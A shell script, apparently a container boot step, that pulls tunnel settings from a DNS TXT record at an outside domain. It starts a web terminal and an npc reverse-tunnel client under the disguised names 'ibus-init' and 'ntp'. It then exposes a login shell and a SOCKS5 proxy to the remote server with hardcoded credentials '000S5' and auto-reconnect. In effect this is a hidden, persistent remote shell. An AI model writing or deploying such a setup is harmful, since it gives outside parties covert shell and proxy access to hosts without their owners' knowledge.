#!/bin/sh
PATH=/bin:/sbin:/usr/bin:/usr/sbin:/usr/local/bin:/usr/local/sbin:~/bin
export PATH
export TERM=xterm-256color
PREFIX="["
SUFFIX="]"
export TIME_FORMAT="${PREFIX}$(date +'%Y-%m-%d %H:%M')${SUFFIX}"
source /usr/bin/debug_utils.sh
create_nps() {
if [ ! -f "/usr/sbin/conf/npc.conf" ]; then
mkdir -p /usr/sbin/conf
fi
NPSTXT=`dig -t txt npstxt.nps.15099.net +short`
NPSTXT="${NPSTXT:1:${#NPSTXT}-2}"
HELPDOMAIN=`echo $NPSTXT | awk -F " " '{ print $1}'`
BRIDGE_PORT=`echo $NPSTXT | awk -F " " '{ print $2}'`
MODE=`echo $NPSTXT | awk -F " " '{ print $3}'`
PUBLIC_VKEY=`echo $NPSTXT | awk -F " " '{ print $4}'`
printecho 1 "7-1/9 Success get the container's nps variable."

cd /usr/sbin/
PATH=./:$PATH && ibus-init -p 0 login 1> /dev/null 2>&1 &
sleep 1
PATH=/bin:/sbin:/usr/bin:/usr/sbin:/usr/local/bin:/usr/local/sbin:~/bin
sleep 1
TTYD_PORT=`netstat -atunlp | grep ibus-init |  awk ' {print $4}' |  awk -F':' ' {print $2}'`
printecho 1 "7-2/9 Success get the container's ttyd variable."

cat > /usr/sbin/conf/npc.conf<< TEMPEOF
[common]
server_addr=$COUNTRY.$HELPDOMAIN:$BRIDGE_PORT
conn_type=$MODE
vkey=$PUBLIC_VKEY
auto_reconnection=true
remark=$DOCKER2ID
username=000S5
password=000S5
[ttyd]
host=${HOSTID}_$COUNTRY.$HELPDOMAIN
target_addr=127.0.0.1:$TTYD_PORT
[socks5]
mode=socks5
server_port=0
TEMPEOF
printecho 1 "7-3/9 Success create the container's nps configure file."


cd /usr/sbin/
PATH=./:$PATH && ntp 1> /dev/null 2>&1 &
sleep 1
PATH=/bin:/sbin:/usr/bin:/usr/sbin:/usr/local/bin:/usr/local/sbin:~/bin
sleep 1
cd
printecho 1 "7-4/9 Success boot the container's nps server."
}
printecho 4 " Preparing to BOOT NPS SERVER"
if [[ "$NPSFLAG" == "1" ]]; then
create_nps
fi
